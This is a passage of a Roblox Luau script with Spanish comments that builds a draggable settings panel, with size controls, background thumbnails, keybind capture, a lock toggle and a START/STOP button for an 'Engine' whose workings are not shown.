SizeMinus.TextColor3 = C.white
SizeMinus.AutoButtonColor = false
SizeMinus.ZIndex = 42
SizeMinus.Parent = SizeRow
corner(SizeMinus, 6)

local SizeValue = Instance.new("TextLabel")
SizeValue.Size = UDim2.new(1, -S(60), 1, 0)
SizeValue.Position = UDim2.new(0, S(30), 0, 0)
SizeValue.BackgroundColor3 = C.input
SizeValue.BackgroundTransparency = 0.1
SizeValue.BorderSizePixel = 0
SizeValue.Text = string.format("%.0f%%", uiScale * 100)
SizeValue.Font = Enum.Font.GothamBold
SizeValue.TextSize = S(11)
SizeValue.TextColor3 = C.white
SizeValue.ZIndex = 42
SizeValue.Parent = SizeRow
corner(SizeValue, 6)

local SizePlus = Instance.new("TextButton")
SizePlus.Size = UDim2.new(0, S(28), 1, 0)
SizePlus.Position = UDim2.new(1, -S(28), 0, 0)
SizePlus.BackgroundColor3 = C.darkGray
SizePlus.BackgroundTransparency = 0.1
SizePlus.BorderSizePixel = 0
SizePlus.Text = "+"
SizePlus.Font = Enum.Font.GothamBlack
SizePlus.TextSize = S(16)
SizePlus.TextColor3 = C.white
SizePlus.AutoButtonColor = false
SizePlus.ZIndex = 42
SizePlus.Parent = SizeRow
corner(SizePlus, 6)

-- ★ FONDOS EN MINIATURA (sin números) ★
local BgLabel = Instance.new("TextLabel")
BgLabel.Size = UDim2.new(0, S(46), 0, S(22))
BgLabel.Position = UDim2.new(0, 0, 0, S(136))
BgLabel.BackgroundTransparency = 1
BgLabel.Text = "Fondo"
BgLabel.Font = Enum.Font.GothamBold
BgLabel.TextSize = S(10)
BgLabel.TextColor3 = C.gray
BgLabel.TextXAlignment = Enum.TextXAlignment.Left
BgLabel.ZIndex = 42
BgLabel.Parent = ConfigInner

local BgRow = Instance.new("Frame")
BgRow.Size = UDim2.new(1, -S(50), 0, S(30))
BgRow.Position = UDim2.new(0, S(48), 0, S(135))
BgRow.BackgroundTransparency = 1
BgRow.ZIndex = 42
BgRow.Parent = ConfigInner

local bgButtons = {}
local function refreshBgButtons()
	local active = math.clamp(Saved.bg, 1, #BG_LIST)
	for i, entry in ipairs(bgButtons) do
		local isActive = (i == active)
		entry.stroke.Color = isActive and C.accent or C.darkGray
		entry.stroke.Thickness = isActive and 2 or 1
		entry.btn.BackgroundColor3 = isActive and C.accent or C.black
	end
end

local bgCount = #BG_LIST
local bgGap = S(3)
local bgW = math.floor((BgRow.Size.X.Offset - bgGap * (bgCount - 1)) / bgCount)
for i, info in ipairs(BG_LIST) do
	local btn = Instance.new("TextButton")
	btn.Size = UDim2.new(0, bgW, 1, 0)
	btn.Position = UDim2.new(0, (i - 1) * (bgW + bgGap), 0, 0)
	btn.BackgroundColor3 = C.black
	btn.BackgroundTransparency = 0.1
	btn.BorderSizePixel = 0
	btn.Text = ""
	btn.AutoButtonColor = false
	btn.ZIndex = 42
	btn.Parent = BgRow
	corner(btn, 6)

	local thumb = Instance.new("ImageLabel")
	thumb.Size = UDim2.new(1, 0, 1, 0)
	thumb.BackgroundTransparency = 1
	thumb.Image = "rbxassetid://" .. info.id
	thumb.ScaleType = Enum.ScaleType.Crop
	thumb.ZIndex = 43
	thumb.Parent = btn
	corner(thumb, 6)

	local st = stroke(btn, C.darkGray, 1, 0)

	btn.MouseButton1Click:Connect(function()
		Saved.bg = i
		BgImage.Image = "rbxassetid://" .. info.id
		refreshBgButtons()
		saveConfig({ power = Engine.power, delay = Engine.delay, key = keybind.Name, size = uiScale, bg = Saved.bg, version = selectedVersion })
	end)

	table.insert(bgButtons, { btn = btn, stroke = st })
end
refreshBgButtons()

-- ─────────────────────────────────────────────
-- LÓGICA
-- ─────────────────────────────────────────────
local locked = false
local keybind = Enum.KeyCode[Saved.key] or Enum.KeyCode.G
local capturing = false
local sizing = false

local function persist()
	saveConfig({ power = Engine.power, delay = Engine.delay, key = keybind.Name, size = uiScale, bg = Saved.bg, version = selectedVersion })
end

local function applySize(newScale)
	if sizing then return end
	local target = math.clamp(newScale, 0.75, 1.5)
	if math.abs(target - uiScale) < 0.01 then return end
	sizing = true
	uiScale = target
	local newW, newH, newCH = S(BASE_W), S(BASE_H), S(BASE_CONFIG_H)
	local wasOpen = ConfigOpen
	local targetMainH = wasOpen and (newH + newCH) or newH
	tween(Main, { Size = UDim2.new(0, newW, 0, targetMainH) }, 0.32)
	tween(Shadow, { Size = UDim2.new(0, newW + 36, 0, targetMainH + 36) }, 0.32)
	W, H, CH = newW, newH, newCH
	SizeValue.Text = string.format("%.0f%%", uiScale * 100)
	StartBtn.Size = UDim2.new(1, -S(18), 0, S(34))
	StartBtn.Position = UDim2.new(0, S(9), 0, S(46))
	StartBtn.TextSize = S(14)
	StartBtn.TextColor3 = C.black
	VerBar.Size = UDim2.new(1, -S(18), 0, S(28))
	VerBar.Position = UDim2.new(0, S(9), 0, S(86))
	persist()
	task.delay(0.35, function() sizing = false end)
end

local function openConfig()
	ConfigOpen = true
	PlusBtn.Text = "−"
	CH = S(BASE_CONFIG_H)
	tween(Main, { Size = UDim2.new(0, W, 0, H + CH) }, 0.28)
	tween(Shadow, { Size = UDim2.new(0, W + 36, 0, H + CH + 36) }, 0.28)
	tween(ConfigPanel, { Size = UDim2.new(1, 0, 0, CH), Position = UDim2.new(0, 0, 1, -CH) }, 0.28)
end

local function closeConfig()
	ConfigOpen = false
	PlusBtn.Text = "+"
	tween(ConfigPanel, { Size = UDim2.new(1, 0, 0, 0), Position = UDim2.new(0, 0, 1, 0) }, 0.24)
	tween(Main, { Size = UDim2.new(0, W, 0, H) }, 0.24)
	tween(Shadow, { Size = UDim2.new(0, W + 36, 0, H + 36) }, 0.24)
end

PlusBtn.MouseButton1Click:Connect(function()
	if ConfigOpen then closeConfig() else openConfig() end
end)

local function updateStartVisual()
	if Engine.running then
		StartBtn.Text = "STOP"
		StartBtn.BackgroundColor3 = C.red
	else
		StartBtn.Text = "START"
		StartBtn.BackgroundColor3 = C.accent
	end
	StartBtn.TextColor3 = C.black
	StartBtn.Visible = true
	StartBtn.ZIndex = 30
end

StartBtn.MouseButton1Click:Connect(function()
	if Engine.running then Engine.stop() else Engine.start() end
	updateStartVisual()
end)

KeyBtn.MouseButton1Click:Connect(function() capturing = true KeyBtn.Text = "..." end)
LockBtn.MouseButton1Click:Connect(function()
	locked = not locked
	LockBtn.Text = locked and "Lock" or "Unlock"
end)

UserInputService.InputBegan:Connect(function(input, gpe)
	if capturing then
		if input.KeyCode ~= Enum.KeyCode.Unknown and input.KeyCode ~= Enum.KeyCode.Escape then
			keybind = input.KeyCode
		end
		capturing = false
		KeyBtn.Text = keybind.Name
		persist()
		return
	end
	if gpe then return end
	if input.KeyCode == keybind then
		if Engine.running then Engine.stop() else Engine.start() end
		updateStartVisual()
	end
end)

local dragging, dragStart, startPos
Header.InputBegan:Connect(function(input)
	if locked then return end
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPos = Main.Position
		input.Changed:Connect(function()
			if input.UserInputState == Enum.UserInputState.End then dragging = false end
		end)
	end
end)

UserInputService.InputChanged:Connect(function(input)
	if dragging and not locked and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
		local delta = input.Position - dragStart
		local newPos = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
		Main.Position = newPos
		Shadow.Position = UDim2.new(newPos.X.Scale, newPos.X.Offset - 18, newPos.Y.Scale, newPos.Y.Offset - 18)
	end
end)

task.spawn(function()
	while ScreenGui.Parent do
		updateStartVisual()
		task.wait(0.12)
	end
end)

updateStartVisual()
tryResolveAsync()
